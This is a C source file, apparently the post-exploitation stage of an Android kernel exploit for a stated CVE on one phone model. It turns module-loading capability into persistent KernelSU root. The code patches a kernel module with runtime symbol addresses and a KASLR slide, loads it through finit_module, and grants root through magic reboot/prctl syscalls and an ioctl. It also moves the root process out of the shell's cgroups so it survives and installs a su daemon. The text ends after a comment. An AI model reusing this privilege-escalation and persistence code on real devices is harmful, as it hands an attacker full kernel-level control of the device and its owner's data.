/*
 * CVE-2026-99491 S26U endgame.
 *
 * The exploit itself only needs CAP_SYS_MODULE in the victim.  This file
 * turns that into a persistent KernelSU install, using the same module and
 * flow as the 98260 app:
 *
 *   - fail closed unless uname -r matches a kernel profile, a KernelSU-family
 *     manager (including OneSU Manager) is installed, and the module SHA-256
 *     is in the whitelist generated from that profile's assets.json entries;
 *   - patch the module for this boot with ko_patch.c (vermagic, kallsyms
 *     VAs from the pinned ko-syms table, track_throne -> init_cred); the
 *     pinned module keeps its own late-load flag;
 *   - the victim child loads it with finit_module(..., "allow_shell=1");
 *   - GRANT_ROOT through the KernelSU reboot magic, then install ksud and
 *     verify su from the parent.
 *
 * Nothing here is embedded: the module, ko-syms table and ksud are staged
 * beside the binary (or overridable with CVE99491_MODULE / CVE99491_SYMS /
 * CVE99491_KSUD).
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "s26u_runtime.h"
#include "profile_modules.h"
#define KSU_PKG   "one.su.kernelsu"

#define KSU_MAGIC1 0xdeadbeefU
#define KSU_MAGIC2 0xcafebabeU
#define KSU_IOCTL_GRANT_ROOT 0x4b01UL

#define KO_PATCHED "/data/local/tmp/99491-ksu-patched.ko"
#define KSUD_STAGE "/data/local/tmp/99491-ksud"
#define APP_PROOF "CVE99491_APP_ROOT_PROOF"
/* KernelSU Next late-load daemonizes: its module stages share a 35s boot
 * deadline, then it force-stops and restarts the manager.  Wait long enough
 * for that restart before touching ksud, su, SELinux or feature config. */
#define LATE_LOAD_WAIT_MS 45000L

extern int ko_patch_cli(int argc, char **argv);
extern unsigned long long g_slide;

static char g_ksud[512] = KSUD_STAGE;
static char g_manager_pkg[128];
static int g_su_ok;
static int g_bad_dispatch;
static char g_self_exe[512];
static int g_manager_appid;
static char g_module_sha[65];
static char g_flavor[32];

static void write_app_receipt(void);

/* ---------------------------------------------------------------- SHA-256 */

struct sha256 {
    uint32_t h[8];
    uint64_t len;
    unsigned char buf[64];
    size_t used;
};

static const uint32_t sha_k[64] = {
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1,
    0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
    0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786,
    0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
    0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
    0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
    0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a,
    0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
    0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2
};

static uint32_t ror32(uint32_t x, int n)
{
    return (x >> n) | (x << (32 - n));
}

static void sha256_block(struct sha256 *s, const unsigned char *p)
{
    uint32_t w[64], a, b, c, d, e, f, g, h;

    for (int i = 0; i < 16; i++)
        w[i] = ((uint32_t)p[i * 4] << 24) | ((uint32_t)p[i * 4 + 1] << 16) |
               ((uint32_t)p[i * 4 + 2] << 8) | p[i * 4 + 3];
    for (int i = 16; i < 64; i++) {
        uint32_t x = w[i - 15], y = w[i - 2];

        w[i] = w[i - 16] + (ror32(x, 7) ^ ror32(x, 18) ^ (x >> 3)) + w[i - 7] +
               (ror32(y, 17) ^ ror32(y, 19) ^ (y >> 10));
    }
    a = s->h[0]; b = s->h[1]; c = s->h[2]; d = s->h[3];
    e = s->h[4]; f = s->h[5]; g = s->h[6]; h = s->h[7];
    for (int i = 0; i < 64; i++) {
        uint32_t t1 = h + (ror32(e, 6) ^ ror32(e, 11) ^ ror32(e, 25)) +
                      ((e & f) ^ (~e & g)) + sha_k[i] + w[i];
        uint32_t t2 = (ror32(a, 2) ^ ror32(a, 13) ^ ror32(a, 22)) +
                      ((a & b) ^ (a & c) ^ (b & c));

        h = g; g = f; f = e; e = d + t1;
        d = c; c = b; b = a; a = t1 + t2;
    }
    s->h[0] += a; s->h[1] += b; s->h[2] += c; s->h[3] += d;
    s->h[4] += e; s->h[5] += f; s->h[6] += g; s->h[7] += h;
}

static void sha256_init(struct sha256 *s)
{
    s->h[0] = 0x6a09e667; s->h[1] = 0xbb67ae85;
    s->h[2] = 0x3c6ef372; s->h[3] = 0xa54ff53a;
    s->h[4] = 0x510e527f; s->h[5] = 0x9b05688c;
    s->h[6] = 0x1f83d9ab; s->h[7] = 0x5be0cd19;
    s->len = 0;
    s->used = 0;
}

static void sha256_update(struct sha256 *s, const unsigned char *p, size_t n)
{
    s->len += n;
    while (n) {
        size_t k = 64 - s->used;

        if (k > n)
            k = n;
        memcpy(s->buf + s->used, p, k);
        s->used += k;
        p += k;
        n -= k;
        if (s->used == 64) {
            sha256_block(s, s->buf);
            s->used = 0;
        }
    }
}

static void sha256_final(struct sha256 *s, unsigned char out[32])
{
    uint64_t bits = s->len * 8;
    unsigned char pad[72];
    size_t padlen = (s->used < 56) ? (56 - s->used) : (120 - s->used);

    memset(pad, 0, sizeof(pad));
    pad[0] = 0x80;
    for (int i = 0; i < 8; i++)
        pad[padlen + i] = (unsigned char)(bits >> (56 - 8 * i));
    sha256_update(s, pad, padlen + 8);
    for (int i = 0; i < 8; i++) {
        out[i * 4] = (unsigned char)(s->h[i] >> 24);
        out[i * 4 + 1] = (unsigned char)(s->h[i] >> 16);
        out[i * 4 + 2] = (unsigned char)(s->h[i] >> 8);
        out[i * 4 + 3] = (unsigned char)s->h[i];
    }
}

static int sha256_file(const char *path, char hex[65])
{
    unsigned char buf[65536], dig[32];
    struct sha256 s;
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return -1;
    sha256_init(&s);
    while ((n = read(fd, buf, sizeof(buf))) > 0)
        sha256_update(&s, buf, (size_t)n);
    close(fd);
    if (n < 0)
        return -1;
    sha256_final(&s, dig);
    for (int i = 0; i < 32; i++)
        sprintf(hex + i * 2, "%02x", dig[i]);
    hex[64] = 0;
    return 0;
}

/* --------------------------------------------------------------- helpers */

static long now_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

/* Endgame progress log in the app private files dir next to root.receipt
 * (root.endgame.log).  The app reads it directly, so the reason for a
 * failure stays visible even after Shizuku has stopped. */
static int elog_path(char *out, size_t cap)
{
    const char *r = getenv("CVE_RECEIPT_FILE");
    const char *suf;
    size_t base;

    if (!r || !*r)
        return -1;
    suf = strstr(r, "/root.receipt");
    if (!suf || strcmp(suf, "/root.receipt") != 0)
        return -1;
    base = (size_t)(suf - r);
    if (base + 24 >= cap)
        return -1;
    memcpy(out, r, base);
    strcpy(out + base, "/root.endgame.log");
    return 0;
}

static void elog_reset(void)
{
    char path[600];
    int fd;

    if (elog_path(path, sizeof(path)) != 0)
        return;
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        (void)fchmod(fd, 0644);
        close(fd);
    }
}

static void elog(const char *fmt, ...)
{
    char path[600], line[1024];
    struct timespec ts;
    va_list ap;
    int n, fd;

    if (elog_path(path, sizeof(path)) != 0)
        return;
    clock_gettime(CLOCK_REALTIME, &ts);
    n = snprintf(line, sizeof(line), "[%ld.%03ld] ",
                 (long)ts.tv_sec, ts.tv_nsec / 1000000L);
    if (n < 0)
        return;
    va_start(ap, fmt);
    n += vsnprintf(line + n, sizeof(line) - (size_t)n - 1, fmt, ap);
    va_end(ap);
    if (n < 0)
        return;
    if ((size_t)n >= sizeof(line) - 1)
        n = (int)sizeof(line) - 2;
    line[n++] = '\n';
    fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd >= 0) {
        (void)!write(fd, line, (size_t)n);
        (void)fchmod(fd, 0644);
        close(fd);
    }
}

/* Move this root process out of the shell/Shizuku cgroup before late-load.
 * Shizuku and every process started from its shell share the adbd session
 * cgroup; when that session ends during late-load (the manager restart),
 * Android kills the whole cgroup, even after setsid().  ksud does the same
 * switch in su/unload/late-load so its processes survive their parent shell. */
static void escape_cgroups(void)
{
    static const char *const paths[] = {
        "/acct/cgroup.procs",
        "/dev/cg2_bpf/cgroup.procs",
        "/sys/fs/cgroup/cgroup.procs",
        "/dev/memcg/apps/cgroup.procs",
        NULL
    };
    char pid[32];
    int n = snprintf(pid, sizeof(pid), "%d", (int)getpid());
    int moved = 0;

    if (n <= 0 || (size_t)n >= sizeof(pid))
        return;
    for (int i = 0; paths[i]; i++) {
        int fd = open(paths[i], O_WRONLY | O_CLOEXEC);

        if (fd < 0)
            continue;
        if (write(fd, pid, (size_t)n) == n)
            moved++;
        close(fd);
    }
    printf("[ksu] cgroup escape writes=%d\n", moved);
    elog("cgroup escape writes=%d", moved);
}

static int copy_file(const char *src, const char *dst, int mode)
{
    unsigned char buf[65536];
    int in = open(src, O_RDONLY | O_CLOEXEC);
    int out;
    ssize_t n;

    if (in < 0)
        return -1;
    out = open(dst, O_CREAT | O_TRUNC | O_WRONLY | O_CLOEXEC, mode);
    if (out < 0) {
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof(buf))) > 0) {
        unsigned char *p = buf;
        ssize_t left = n;

        while (left > 0) {
            ssize_t w = write(out, p, (size_t)left);

            if (w <= 0) {
                close(in);
                close(out);
                return -1;
            }
            p += w;
            left -= w;
        }
    }
    close(in);
    close(out);
    if (n < 0)
        return -1;
    chmod(dst, mode);
    return 0;
}

static int run_argv(char *const av[], char *out, size_t cap, long timeout_ms)
{
    int op[2] = { -1, -1 };
    pid_t p;
    long dl;
    size_t used = 0;
    int st = -1;

    if (out && cap) {
        if (pipe(op) != 0)
            return -1;
    }
    p = fork();
    if (p == 0) {
        if (op[1] >= 0) {
            dup2(op[1], STDOUT_FILENO);
            dup2(op[1], STDERR_FILENO);
            close(op[0]);
            close(op[1]);
        }
        execv(av[0], av);
        _exit(127);
    }
    if (p < 0)
        return -1;
    if (op[1] >= 0)
        close(op[1]);
    if (op[0] >= 0)
        fcntl(op[0], F_SETFL, O_NONBLOCK);
    dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        int w = waitpid(p, &st, WNOHANG);

        if (w == p)
            break;
        if (op[0] >= 0 && out && used + 1 < cap) {
            ssize_t r = read(op[0], out + used, cap - 1 - used);

            if (r > 0)
                used += (size_t)r;
        } else if (op[0] >= 0) {
            char tmp[512];

            (void)!read(op[0], tmp, sizeof(tmp));
        }
        usleep(20000);
    }
    if (st < 0 || !WIFEXITED(st)) {
        kill(p, SIGKILL);
        waitpid(p, &st, 0);
        if (op[0] >= 0)
            close(op[0]);
        if (out && cap)
            out[used] = 0;
        return -1;
    }
    if (op[0] >= 0) {
        for (;;) {
            ssize_t r;

            if (out && used + 1 < cap) {
                r = read(op[0], out + used, cap - 1 - used);
                if (r <= 0)
                    break;
                used += (size_t)r;
            } else {
                char tmp[512];

                if (read(op[0], tmp, sizeof(tmp)) <= 0)
                    break;
            }
        }
        close(op[0]);
    }
    if (out && cap)
        out[used] = 0;
    return WEXITSTATUS(st);
}

/* Run a shell command as root: through su when the KernelSU channel is
 * usable, otherwise from the current (GRANT_ROOT) root creds. */
static int stage_cmd(const char *cmd, char *out, size_t cap, long timeout_ms)
{
    char *av[4];

    if (g_su_ok) {
        av[0] = (char *)"/system/bin/su";
        av[1] = (char *)"-c";
        av[2] = (char *)cmd;
        av[3] = NULL;
    } else {
        av[0] = (char *)"/system/bin/sh";
        av[1] = (char *)"-c";
        av[2] = (char *)cmd;
        av[3] = NULL;
    }
    return run_argv(av, out, cap, timeout_ms);
}

static int su_cmd_timeout(const char *cmd, char *out, size_t cap,
                          long timeout_ms)
{
    char *av[] = { (char *)"/system/bin/su", (char *)"-c", (char *)cmd, NULL };

    return run_argv(av, out, cap, timeout_ms);
}

static int module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];
    int live = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            live = 1;
            break;
        }
    }
    fclose(f);
    return live;
}

static int grant_root(void)
{
    int fd = -1;
    long rc, g;

    /* Try prctl-based KernelSU grant first (works on newer KSU/OneSU-family forks). */
    errno = 0;
    rc = syscall(SYS_prctl, 0xdeadbeefu, 0u, 0u, 0u, 0u);
    printf("[ksu] prctl grant rc=%ld errno=%d uid=%d euid=%d\n", rc, errno,
           (int)getuid(), (int)geteuid());
    if (geteuid() == 0)
        return 0;

    errno = 0;
    rc = syscall(SYS_reboot, KSU_MAGIC1, KSU_MAGIC2, 0, &fd);
    printf("[ksu] grant fd rc=%ld errno=%d fd=%d\n", rc, errno, fd);
    /* The reboot syscall itself fails (EPERM/EINVAL); it only carries the
     * kprobe magic.  The module installs the ksu driver fd via task_work
     * before returning to userspace, so a valid fd arrives even when
     * rc < 0.  Key off fd, not rc. */
    if (fd < 0)
        return (geteuid() == 0) ? 0 : -1;
    errno = 0;
    g = ioctl(fd, KSU_IOCTL_GRANT_ROOT, 0);
    printf("[ksu] GRANT_ROOT rc=%ld errno=%d uid=%d euid=%d\n", g, errno,
           (int)getuid(), (int)geteuid());
    close(fd);
    return (g == 0 || geteuid() == 0) ? 0 : -1;
}

/* Take root from the live kernel itself and leave the shell/Shizuku cgroup:
 * cleanup must not depend on su (late-load restarts the manager) and must
 * survive the end of Shizuku's session.  Returns 0 when this parent is root
 * and switched its cgroup. */
static int parent_take_root(void)
{
    if (grant_root() != 0 || geteuid() != 0)
        return -1;
    g_su_ok = 0;
    escape_cgroups();
    return 0;
}

static int self_dir(char *out, size_t cap)
{
    ssize_t n = readlink("/proc/self/exe", out, cap - 1);
    char *slash;

    if (n <= 0)
        return -1;
    out[n] = 0;
    slash = strrchr(out, '/');
    if (!slash)
        return -1;
    *slash = 0;
    return 0;
}

static const char *self_exe_path(void)
{
    ssize_t n;

    if (g_self_exe[0])
        return g_self_exe;
    n = readlink("/proc/self/exe", g_self_exe, sizeof(g_self_exe) - 1);
    if (n <= 0) {
        g_self_exe[0] = 0;
        return g_self_exe;
    }
    g_self_exe[n] = 0;
    return g_self_exe;
}

static const char *pick_file(const char *env, const char *dir,
                             const char *name, char *buf, size_t cap)
{
    const char *e = env && *env ? getenv(env) : NULL;

    if (e && access(e, R_OK) == 0)
        return e;
    if (dir && *dir) {
        snprintf(buf, cap, "%s/%s", dir, name);
        if (access(buf, R_OK) == 0)
            return buf;
    }
    snprintf(buf, cap, "/data/local/tmp/99491/%s", name);
    if (access(buf, R_OK) == 0)
        return buf;
    return NULL;
}

/* --------------------------------------------------------------- manager */

static int manager_dir_ok(const char *dir, const char *pkg, char *apk,
                          size_t apkcap)
{
    static const char *rel[] = {
        "/lib/arm64/libksud.so",
        "/lib/arm64-v8a/libksud.so",
    };
    char p[1024];

    snprintf(p, sizeof(p), "%s/base.apk", dir);
    if (access(p, R_OK) != 0)
        return -1;
    for (size_t i = 0; i < sizeof(rel) / sizeof(rel[0]); i++) {
        char lp[1200];

        snprintf(lp, sizeof(lp), "%s%s", dir, rel[i]);
        if (access(lp, R_OK) == 0) {
            snprintf(apk, apkcap, "%s", p);
            return 0;
        }
    }
    (void)pkg;
    return -1;
}

/* Locate an installed manager package.  `pm path` can take several seconds
 * when the system is loaded, so the /data/app scan is authoritative and
 * `pm` is only a fallback. */
static int find_manager_for_pkg(const char *pkg, char *apk, size_t apkcap,
                                char *lib, size_t libcap, int *appid)
{
    char out[2048] = "";
    char *av[] = { (char *)"/system/bin/pm", (char *)"path",
                   (char *)pkg, NULL };
    char *line, *dir;
    struct stat st;
    int app_uid = -1;
    size_t plen = strlen(pkg);
    char dpath[256];
    static const char *cand[] = {
        "/lib/arm64/libksud.so",
        "/lib/arm64-v8a/libksud.so",
    };

    apk[0] = 0;
    {
        DIR *d = opendir("/data/app");
        struct dirent *e;

        if (d) {
            while ((e = readdir(d)) != NULL) {
                char sub[1024];
                struct stat dst;

                if (e->d_name[0] == '.')
                    continue;
                if (strncmp(e->d_name, pkg, plen) == 0 &&
                    e->d_name[plen] == '-') {
                    snprintf(sub, sizeof(sub), "/data/app/%s", e->d_name);
                    if (manager_dir_ok(sub, pkg, apk, apkcap) == 0)
                        break;
                } else {
                    char s1[1024];
                    DIR *d2;
                    struct dirent *e2;

                    snprintf(s1, sizeof(s1), "/data/app/%s", e->d_name);
                    if (stat(s1, &dst) != 0 || !S_ISDIR(dst.st_mode))
                        continue;
                    d2 = opendir(s1);
                    if (!d2)
                        continue;
                    while ((e2 = readdir(d2)) != NULL) {
                        if (strncmp(e2->d_name, pkg, plen) == 0 &&
                            e2->d_name[plen] == '-') {
                            snprintf(sub, sizeof(sub), "%s/%s", s1,
                                     e2->d_name);
                            if (manager_dir_ok(sub, pkg, apk, apkcap) == 0)
                                break;
                            sub[0] = 0;
                        }
                    }
                    closedir(d2);
                    if (sub[0])
                        break;
                }
            }
            closedir(d);
        }
    }
    if (!apk[0]) {
        int rr;

        if (getenv("CVE99491_DBGMF"))
            printf("[mfd] scan miss, pm fallback\n");
        rr = run_argv(av, out, sizeof(out), 30000);
        if (getenv("CVE99491_DBGMF"))
            printf("[mfd] pm rc=%d out=%.140s\n", rr, out);
        if (rr != 0)
            return -1;
        line = strstr(out, "package:");
        if (!line)
            return -1;
        line += 8;
        for (char *p = line; *p; p++) {
            if (*p == '\n' || *p == '\r') {
                *p = 0;
                break;
            }
        }
        if (strncmp(line, "/data/app/", 10) != 0)
            return -1;
        snprintf(apk, apkcap, "%s", line);
    }
    if (stat(apk, &st) != 0)
        return -1;
    *appid = (int)(st.st_uid % 100000u); /* apk may be owned by system */
    snprintf(dpath, sizeof(dpath), "/data/user/0/%s", pkg);
    if (stat(dpath, &st) == 0)
        app_uid = (int)(st.st_uid % 100000u);
    else {
        snprintf(dpath, sizeof(dpath), "/data/data/%s", pkg);
        if (stat(dpath, &st) == 0)
            app_uid = (int)(st.st_uid % 100000u);
    }
    if (app_uid > 0 && app_uid < 100000)
        *appid = app_uid;
    snprintf(lib, libcap, "%s", apk);
    dir = strrchr(lib, '/');
    if (!dir)
        return -1;
    *dir = 0;
    {
        char dirbuf[1024];

        snprintf(dirbuf, sizeof(dirbuf), "%s", lib);
        for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++) {
            int ac;

            snprintf(lib, libcap, "%s%s", dirbuf, cand[i]);
            ac = access(lib, R_OK);
            if (getenv("CVE99491_DBGMF"))
                printf("[mfd] apk=%s lib=%s access=%d\n", apk, lib, ac);
            if (ac == 0)
                return 0;
        }
    }
    return -1;
}

static int find_manager(char *apk, size_t apkcap, char *lib, size_t libcap,
                        int *appid)
{
    static const char *known[] = {
        "one.su.kernelsu",
        "one.su.kernelsu.pr",
        "com.rifsxd.ksunext",
        "me.weishu.kernelsu",
        "com.derq31.kernelsu",
        "com.kowx712.kernelsu",
        "com.sukisu.ultra",
        "com.king.kernelsu",
        "com.dark.ksu.manager",
        NULL
    };
    const char *want = getenv("CVE99491_MANAGER");
    if (!want || !*want) want = getenv("CVE_KSU_MANAGER");
    const char *libenv = getenv("CVE_KSU_MANAGER_LIB");
    const char *appid_env = getenv("CVE_KSU_MANAGER_APPID");
    int env_appid = -1;
    if (appid_env && *appid_env) env_appid = atoi(appid_env);

    if (want && *want) {
        int found = find_manager_for_pkg(want, apk, apkcap, lib, libcap, appid);
        if (libenv && access(libenv, R_OK) == 0) {
            snprintf(lib, libcap, "%s", libenv);
            if (env_appid > 0)
                *appid = env_appid;
            if (found != 0)
                snprintf(apk, apkcap, "%s", want);
            return 0;
        }
        if (found == 0) {
            if (env_appid > 0)
                *appid = env_appid;
            return 0;
        }
        /* last resort: manager appid from env but no lib path */
        if (env_appid > 0) {
            *appid = env_appid;
            snprintf(apk, apkcap, "%s", want);
        }
        return -1;
    }
    if (libenv && access(libenv, R_OK) == 0) {
        /* trust env lib path and infer appid from manager package if given */
        snprintf(lib, libcap, "%s", libenv);
        *appid = env_appid > 0 ? env_appid : 0;
        for (int i = 0; known[i]; i++) {
            char tapk[1024], tlib[1024];
            int ta = 0;
            if (find_manager_for_pkg(known[i], tapk, sizeof(tapk), tlib, sizeof(tlib), &ta) == 0) {
                snprintf(apk, apkcap, "%s", tapk);
                if (env_appid <= 0) *appid = ta;
                snprintf(lib, libcap, "%s", libenv);
                return 0;
            }
        }
        return 0;
    }
    for (int i = 0; known[i]; i++) {
        if (find_manager_for_pkg(known[i], apk, apkcap, lib, libcap, appid) == 0)
            return 0;
    }
    return -1;
}

/* ------------------------------------------------------------- materialize */

int ksu_materialize(void)
{
    struct utsname u;
    char apk[1024], manager_lib[1024], dir[512];
    char modbuf[1024], symbuf[1024], shabuf[65];
    const char *module, *syms;
    const char *profile_id = NULL;
    int appid = 0;
    char slide[32];
    char *patch_av[7];
    {
        char kd[512], kp[700];

        if (self_dir(kd, sizeof(kd)) != 0)
            snprintf(kd, sizeof(kd), "/data/local/tmp");
        snprintf(kp, sizeof(kp), "%s/kmsg_load.txt", kd);
        unlink(kp);
    }

    s26u_profile_init();
    if (uname(&u) != 0) {
        printf("[-] uname failed\n");
        return -1;
    }
    const char *want_rel = g_prof.release[0] ? g_prof.release : "";
    if (!want_rel[0] || strcmp(u.release, want_rel) != 0) {
        printf("[-] unsupported kernel release: %s\n", u.release);
        printf("[-] this profile is gated to %s\n",
               want_rel[0] ? want_rel : "(none)");
        return -1;
    }
    profile_id = cve99491_profile_for_release(u.release);
    if (!profile_id) {
        printf("[-] unsupported kernel release: %s\n", u.release);
        printf("[-] no kernel profile in profile_modules.h\n");
        return -1;
    }
    if (find_manager(apk, sizeof(apk), manager_lib, sizeof(manager_lib),
                     &appid) != 0) {
        const char *want = getenv("CVE99491_MANAGER");
        if (!want || !*want) want = getenv("CVE_KSU_MANAGER");
        printf("[-] no usable KernelSU manager/libksud.so found%s%s\n",
               want ? " for " : "", want ? want : "");
        return -1;
    }
    {
        const char *want = getenv("CVE99491_MANAGER");
        const char *fl = getenv("CVE99491_FLAVOR");
        if (!want || !*want) want = getenv("CVE_KSU_MANAGER");
        if (want && *want)
            snprintf(g_manager_pkg, sizeof(g_manager_pkg), "%s", want);
        if (fl && *fl)
            snprintf(g_flavor, sizeof(g_flavor), "%s", fl);
        g_manager_appid = appid;
        printf("[ksu] manager=%s appid=%d lib=%s\n", want ? want : "(auto)", appid,
               manager_lib);
    }
    if (appid <= 0) {
        printf("[-] manager appid unavailable for %s; refusing to guess\n",
               g_manager_pkg[0] ? g_manager_pkg : "(unknown)");
        return -1;
    }

    if (self_dir(dir, sizeof(dir)) != 0)
        dir[0] = 0;
    module = pick_file("CVE99491_MODULE", dir, "ksu_module.bin", modbuf,
                       sizeof(modbuf));
    syms = pick_file("CVE99491_SYMS", dir, "ko-syms.txt", symbuf,
                     sizeof(symbuf));
    if (!module || !syms) {
        printf("[-] stage ksu_module.bin and ko-syms.txt beside the binary\n");
        return -1;
    }
    if (sha256_file(module, shabuf) != 0) {
        printf("[-] cannot hash %s\n", module);
        return -1;
    }
    if (!cve99491_profile_allows_module(profile_id, shabuf)) {
        size_t i;

        printf("[-] module hash mismatch: %s\n", shabuf);
        printf("[-] rejected hash is not in profile %s whitelist:\n", profile_id);
        for (i = 0; i < sizeof(cve99491_profile_modules) /
                        sizeof(cve99491_profile_modules[0]); i++) {
            if (cve99491_profile_modules[i].profile &&
                strcmp(cve99491_profile_modules[i].profile, profile_id) == 0)
                printf("[-]   %s %s %s\n",
                       cve99491_profile_modules[i].flavor,
                       cve99491_profile_modules[i].module,
                       cve99491_profile_modules[i].sha256);
        }
        printf("[-] refusing to load for %s\n", g_prof.release);
        return -1;
    }
    printf("[ksu] module=%s sha256=%s\n", module, shabuf);
    snprintf(g_module_sha, sizeof(g_module_sha), "%s", shabuf);

    {
        const char *ks = getenv("CVE99491_KSUD_STAGE");

        if (ks && *ks)
            snprintf(g_ksud, sizeof(g_ksud), "%s", ks);
        else
            snprintf(g_ksud, sizeof(g_ksud), "%s", KSUD_STAGE);
    }
    if (copy_file(manager_lib, g_ksud, 0755) != 0) {
        printf("[-] cannot stage ksud at %s\n", g_ksud);
        return -1;
    }
    setenv("CVE99491_KSUD_STAGE", g_ksud, 1);
    printf("[ksu] ksud=%s\n", g_ksud);

    snprintf(slide, sizeof(slide), "%#llx", g_slide);
    unlink(KO_PATCHED);
    patch_av[0] = (char *)"ko_patch";
    patch_av[1] = (char *)module;
    patch_av[2] = (char *)KO_PATCHED;
    patch_av[3] = (char *)syms;
    patch_av[4] = slide;
        patch_av[5] = (char *)g_prof.release;
    patch_av[6] = NULL;

    /* ko_patch reads this to seed ksu_manager_appid for late-load. */
    if (appid > 0) {
        snprintf(symbuf, sizeof(symbuf), "%d", appid);
        setenv("CVE_KSU_MANAGER_APPID", symbuf, 1);
    } else {
        const char *ae = getenv("CVE_KSU_MANAGER_APPID");
        if (ae && atoi(ae) > 0) appid = atoi(ae);
    }
    printf("[ksu] patching module slide=%s appid=%d\n", slide, appid);
    if (ko_patch_cli(6, patch_av) != 0) {
        printf("[-] ko_patch failed; refusing to load an unpatched module\n");
        unlink(KO_PATCHED);
        return -1;
    }
    chmod(KO_PATCHED, 0644);
    setenv("CVE_KSU_PATCHED", KO_PATCHED, 1);
    printf("[ksu] module patched: %s\n", KO_PATCHED);
    return 0;
}

/* ----------------------------------------------------------- child loader */

static void ensure_ksud_path(void)
{
    const char *ks = getenv("CVE99491_KSUD_STAGE");

    if (ks && *ks)
        snprintf(g_ksud, sizeof(g_ksud), "%s", ks);
}

/* OneSU Manager's `late-load` daemonizes before it runs the module stages and only
 * force-stops/restarts the manager after every stage finishes.  Watching the
 * manager pid is therefore a reliable completion signal: until it changes (or
 * appears, if the manager was not running), late-load is still applying module
 * scripts.  Waiting here prevents the auto soft reboot from racing late-load,
 * which otherwise leaves modules half-applied until a second soft reboot. */
/* Find the manager process by matching the full package name in
 * /proc/<pid>/cmdline.  No fork, no shell and no su: late-load restarts the
 * manager, and a su probe in that window can block.  cmdline keeps the full
 * package name, unlike the 15-byte comm field. */
static int manager_pid(void)
{
    DIR *d;
    struct dirent *e;
    int found = -1;

    if (!g_manager_pkg[0])
        return -1;
    d = opendir("/proc");
    if (!d)
        return -1;
    while ((e = readdir(d)) != NULL) {
        char path[64], buf[256];
        ssize_t n;
        int fd;

        if (e->d_name[0] < '0' || e->d_name[0] > '9')
            continue;
        snprintf(path, sizeof(path), "/proc/%s/cmdline", e->d_name);
        fd = open(path, O_RDONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n <= 0)
            continue;
        buf[n] = 0;
        if (strcmp(buf, g_manager_pkg) == 0) {
            found = atoi(e->d_name);
            break;
        }
    }
    closedir(d);
    return found;
}

static int su_root_ready(void)
{
    char out[128], *e;
    long v;

    out[0] = 0;
    if (su_cmd_timeout("id -u", out, sizeof(out), 10000) != 0)
        return 0;
    v = strtol(out, &e, 10);
    return e != out && v == 0;
}

static void wait_late_load_complete(int before)
{
    long start = now_ms();
    long dl = start + LATE_LOAD_WAIT_MS;
    long next_log = start + 5000L;
    int now = -1;

    printf("[ksu] waiting for late-load completion (manager pid=%d)\n", before);
    elog("late-load wait start manager_pid=%d budget_ms=%ld", before,
         LATE_LOAD_WAIT_MS);
    /* Do not run su here: while late-load restarts the manager, a su probe
     * can block for its full timeout and make the app miss the receipt. */
    while (now_ms() < dl) {
        now = manager_pid();
        if (now > 0 && (before <= 0 || now != before)) {
            printf("[ksu] late-load restart observed: manager pid %d -> %d\n",
                   before, now);
            elog("late-load restart observed: manager pid %d -> %d", before,
                 now);
            return;
        }
        if (now_ms() >= next_log) {
            elog("late-load wait: manager pid=%d elapsed_ms=%ld", now,
                 now_ms() - start);
            next_log += 5000L;
        }
        usleep(250000);
    }
    printf("[ksu] late-load completion not observed (manager pid=%d); continuing anyway\n",
           now);
    elog("late-load not observed within %ld ms (manager pid=%d); continuing",
         LATE_LOAD_WAIT_MS, now);
}

/* stage_install() runs once in the root child and again in the parent.  Without
 * a marker the late-load path runs twice, which doubles the wait and can make
 * modules look like they need two soft reboots.  Key the marker by boot_id so a
 * later boot always re-stages, while a second call in the same boot is a no-op. */
static int stage_marker(char *buf, size_t cap)
{
    char boot[64] = "";
    FILE *f = fopen("/proc/sys/kernel/random/boot_id", "r");
    size_t n;

    if (!f)
        return -1;
    n = fread(boot, 1, sizeof(boot) - 1, f);
    fclose(f);
    while (n && (boot[n - 1] == '\n' || boot[n - 1] == '\r'))
        boot[--n] = 0;
    if (!boot[0])
        return -1;
    snprintf(buf, cap, "/data/local/tmp/99491-stage-%s", boot);
    return 0;
}

/* Record exactly which module, flavor, manager and appid were installed for
 * this boot.  The marker is written only after stage_install() succeeds, so a
 * later 99491 run in the same boot can tell whether the live kernelsu module
 * is still compatible with the selected manager. */
